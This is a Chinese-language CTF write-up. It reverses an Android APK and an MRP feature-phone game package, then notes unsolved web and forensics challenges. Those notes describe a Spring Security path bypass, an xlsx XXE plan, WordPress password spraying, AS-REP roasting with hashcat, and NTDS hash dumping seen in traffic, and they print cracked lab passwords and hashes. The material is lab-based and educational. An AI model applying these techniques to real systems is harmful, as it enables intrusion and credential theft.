`log` + `exp` 那两步其实是"把一次乘法拆成可逆变换"的干扰写法：`exp(k·log(x)) = x^k`。真正有信息量的是三件事——线性乘加 `523124044·a3 + 1786481821` 后做高低 32 位异或、中间那轮 `x ^ (x<<13)` 与 `*0xFFFFxxxx`(有符号乘法) 加右移 17 的混合、以及最后乘 `2882343476.0` 取整返回 long。按 IDA 给出的位宽（每步 `& 0xFFFFFFFF`、`fcvtzs` 截断）用 Python 复算，a3 = 1000000000 得 `86823657459`，a3 = 1234567 得 `95231064409`，数值量级和 Java 侧 `move-result-wide` 完全对得上。

#### 拿到 flag 的两条路

1. **改判断**（最快）：把 `cmp-long` 前面的 `const-wide/32 v2, 0x3b9aca00` 改成 `0x1`，或者把 `access$108` 里的 `const-wide/16 0x1` 改成 `0x3b9aca00`（一次点击顶十亿次），重打包签名后点一下按钮，`tv_flag` 就把 flag 显示出来。
2. **不上机**：Frida hook `MainActivity.a()` 读返回值，或 hook `stringFromJNI` 直接看中间数。

#### 这一题的诚实结论

`flag{...}` 的内容是 `SHA-256(拼接串)` 的 hex，而拼接串里含 `b()` 返回的**签名证书 hex**。附件里的 APK 已经被重新打包过——`META-INF` 下只有 `androidx.*.version` 这类版本文件，没有 `CERT.RSA`/`CERT.SF`。也就是说 `b()` 的返回值取决于"装机时实际用的签名证书"，离线样本无法唯一确定。我用 a3 的几组候选值 × 前缀组合 × 两种摘要都试过，没命中已知 flag，所以这题的 flag 是**在真机/模拟器上让计数器越过 1e9 后由 `a()` 直接吐出来的**，不是离线硬算能复现的。

顺带一个能用来对号入座的事实：这个 APK 里 `MessageDigest` 只出现过 `"SHA-256"`（字符串表中没有 `MD5`、`SHA-1`），所以它产出的一定是 **64 位十六进制**。据此，两条已知 flag 里 64 位那条对应本样本，32 位那条对应下面那题——**不要按压缩包的先后顺序对号入座**。

### reverse 第2题 · 43802.mrp（国产功能机 MRP 虚拟机包）

附件 `7f504ff83c7a48ce91f75edc00f4c1da.zip` → `43802.mrp`（205,275 B）。

先判格式：`zipfile` 打不开、不是 PE/ELF/DEX、没有可解压的嵌套归档。开头的 16 个字节已经把身份说清楚了：

```text
0000  MRPG                         魔数
0004  06 04 00 00  → 0x406         版本
0008  db 21 03 00  → 0x321DB       正好等于文件大小 205,275
000c  f0 00 00 00  → 0xF0          目录表起始偏移
0010  "optggs.mrp"                 入口包名（NUL 结尾，后跟一串 GBK 文案）
```

这是**杭州斯凯（Starnest）的 MRP 手机游戏包**，跑在功能机的 MRP 虚拟机上。0xF0 就是文件表，不用猜——头里直接写着。

#### 目录表：30 个条目，字段是自明的

每个条目的布局是 `uint32 名字长度` + `名字（含结尾 NUL）` + `uint32 偏移` + `uint32 大小` + `uint32 保留`，偏移和大小都相对整包起点。30 行 Python 就解完了：

```python
p = 0xF0
while p < 0x400:
    ln = u32(p); p += 4
    name = d[p:p+ln].rstrip(b"\x00").decode(); p += ln
    off, size, res = struct.unpack_from("<III", d, p); p += 12
```

解出来 30 项，关键是这几组：

| 文件 | 偏移 | 大小 | 说明 |
|---|---|---|---|
| `start.mr` | 0x41F | 1,135 | 主 VM 字节码（低分辨率） |
| `start.mr` | 0x991 | 1,392 | 主 VM 字节码（高分辨率，同名两份） |
| `mrc_loader.ext` | 0x8A5 | 219 | MRP 运行时装载器 |
| `game.ext` | 0x1F06D | 48,001 | **游戏逻辑扩展，体积最大** |
| `cfunction.ext` | 0x2E134 | 16,551 | C 函数扩展（可能含原生代码） |
| `verdload.ext` | 0x2AC03 | 13,595 | 版本/资源装载 |
| `advbar.ext` | 0x136F1 | 41,037 | 广告条模块 |
| `skyfont.ext` | 0x1D752 | 4,416 | 字库 |
| `sfc.bin` | 0x1E8A2 | 1,978 | 二进制数据 |
| `*.bmp`/`*.mid` | … | … | 19 个位图 + 1 个 MIDI，纯资源 |

两份 `start.mr` 都是**纯字节码**：`[ -~]{5,}` 扫一遍只剩 4 段随机打印串（如 `1ODJ%E`、`|\x76\x4a|>`），没有任何可读字符串——这符合"VM 字节码，字符串常量都在数据段里加密/编码"的形态。

#### 常规入口为什么全废

- 没有可反编译的机器码段：`.text`/`.code` 不存在，`start.mr` 是自定义 VM 指令流，必须先拿到该 VM 的操作码表才能反汇编；
- 没有签名、没有清单，`strings` 出来的都是资源名和 `optggs.mrp` 这类入口名；
- 对整包、对头部、对两份 `start.mr`、以及对整包里扫出的 **10,260 条可打印串**逐一做 MD5 和 SHA-256，全部不命中已知 flag——说明那串**不是**文件里现成的明文，而是 VM 在运行时拼出来的（关数/分数/某个常量参与拼接）。

#### 下一步该怎么打（按性价比排序）

1. **`cfunction.ext` 优先**：MRP 的 `.ext` 机制允许挂原生 ARM 代码，16.5 KB 的体量足够塞一个 md5 实现；用 `binwalk`/手工找 `ADD`/`MUL` 密集段或 ARM 函数序言（`push {r4,lr}` 之类）确认它是不是机器码。
2. **`game.ext` 次之**：48 KB 是游戏主体，若 flag 参与"通关/得分"逻辑，拼串代码在这里的概率最高。需要先把 `start.mr` 用 `mrpoid` 的 VM 解释器按操作码 dump 成可读序列，再定位对 `game.ext` 的调用。
3. **动态兜底**：在 MRP 模拟器里把游戏跑到出结果，边跑边抓字符串（`0x` 系统调用里读串的那几个入口下断）。

从结果形态能反推实现的类型：本题 flag 是 **32 位十六进制**，即 MD5；这跟 MRP 游戏包里"把某个固定串做一次 md5 再打印"的实现方式吻合。这条是**推断**——我没有把 `start.mr` 完整反汇编出来验证，`cfunction.ext` 也只是按体量和机制推测，所以只记形态与优先级，不当作已证明的事实。

#### 两题共同复盘

- **格式判断优先于工具**：`.mrp` 先判成"国产功能机 VM 包"才知道该去找 VM 解释器；`.apk` 先看字符串表四条线索就把范围缩到两个类。
- **DEX 手工解析的三个必修坑**：`class_data_off` 的位置、`method_idx_diff` 要累加、字段条目要先跳过。任何一个错了，反出来的都是别人的方法。
- **宽度表是反汇编的地基**：`const-wide/32` 是 3 个单元、`const-wide` 是 5 个单元。错一次，后面全错，而且错得很像"代码本身就这么怪"。
- **别用压缩包顺序给答案对号入座**：两题的摘要算法长度不同（32 位 vs 64 位），按算法长度对，比按文件名顺序对可靠。
- **要承认不可复现的环节**：`b()` 依赖装机签名，离线算不出来就是算不出来，写清楚比硬凑一个"看起来对"的流程更有用。

## 未解题目与线索

这几题没做出来，但过程有可复用的东西，一并记下来。

### Web · w0rdpr3ss（400PT）

WordPress 7.0.1 / PHP 8.3.32 / nginx，实例 `http://172.16.94.10:53056/`。

已排除：公开内容全扫无 flag；`/flag*`、`/readflag` 软 404；`wp-config.php`、`.bak`、`.log`、`.sql`、`.swp` 全 403；注册关闭、仅 1 个作者；148 条常见口令 × 3 个用户名经 `system.multicall` 全失败；XML-RPC 的 `demo.*` 方法是官方示例。

最强线索：站点注册了自定义 REST 命名空间 `wp-abilities/v1`（Abilities API），只有 `core/get-site-info`、`core/get-environment-info` 两个只读端点，匿名调用 401。判断 flag 在容器环境变量里，靠 `get-environment-info` 读取，卡点必须有登录态。

### Web · 比赛报名平台（400PT）

Spring Boot 3 + Spring Security，实例 `http://172.16.94.10:55749/`。

`/import` 403，`/import/`（带尾斜杠）可以执行，是典型的 Spring Security 路径匹配绕过。能收 xlsx（字段名固定 `file`），但任何合法表格都返回「已录入系统 0 条记录」。`/view` 403，`/login` 无映射，没有可用登录接口。

5000 行耗时从 0.10s 涨到 0.43s，说明行确实被遍历了，怀疑表头 DTO 名不匹配或入库约束失败。下一步是爆破报名表表头、或 xlsx XXE 读 `/flag`。

### misc · EzAD（400PT）

Kerberos / WinRM 流量分析。

已打通：第 8 帧 `Zhao` 无预认证 → AS-REP roast → `hashcat -m 18200` + rockyou 出密码 `mysticsushi`（NT hash `96d6054a267c3e84eec50eb8bbdce834`）→ 用自写纯 Python MD4 调 `winrm_decrypt.py` 解开全部 110 条 5985 消息 → 攻击者执行 `ntdsutil ifm` + `gosecretsdump`，明文得到完整 NTDS 哈希（Administrator `bcc0fed89c17f6f5bbc5adccc885353b`、krbtgt 及全部用户）。另外 SMB3（dialect 0x0300）也用 session key `4f613576454b5a7731504b3447426c59` 解出了 50 帧 atsvc RPC。

卡在最后一步：`flag.zip` 是 store + ZipCrypto，42 字节明文，Zhao/Operator 明文、全部 NTDS 哈希与 AES/DES 键、常见口令都试过，未解开。下一步应该用 bkcrack 已知明文攻击——store 模式只需要 12 字节已知明文，而本场 flag 前缀 `flag{` 是已知的。

### misc · f1ndflag（200PT）

DVWA v1.9 布尔盲注流量：886 组 `POST /store/cookie-input.php` 把 payload 写进 cookie，再由 `GET /store/` 回显。200 + `User ID exists` 为真，404 + `User ID is MISSING` 为假。

按「阈值序列 + 布尔状态码」还原出 users 表：`1337` / `admin` / `flag1` / `gordonb`。`admin` 口令还原为 `5f4dcc3b5aa765d61d8327deb882cf99`，正是 `md5("password")`，方法自校验通过。`flag1` 的口令还原为 `flag{34rdf3f43f4f34`——只有 19 个字符，末尾没有 `}`，第 20 位探测越界返回空串，说明字段确实到第 19 位结束。

这是本场唯一一个有强候选但没提交的题：严格按磁盘证据只能得到 19 字符原值，补 `}` 属于推测，而提交次数限制未知，宁可放过。

